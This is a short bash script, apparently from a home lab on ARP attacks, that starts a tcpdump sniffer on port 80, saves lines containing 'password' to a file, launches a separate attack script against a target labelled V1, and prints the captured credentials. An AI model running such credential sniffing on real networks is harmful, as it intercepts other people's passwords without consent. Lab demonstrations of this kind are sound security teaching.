#!/bin/bash
# usage: sudo bash proof_attacker.sh   (start this FIRST, then run proof_victim.sh)
rm -f /tmp/creds.txt
timeout 32 tcpdump -l -A -i enp0s3 'tcp port 80' 2>/dev/null | grep --line-buffered -i password > /tmp/creds.txt &
bash /media/sf_arp/attacks/run_attack.sh V1 28
sleep 4
echo "=== captured by the attacker ==="; head -5 /tmp/creds.txt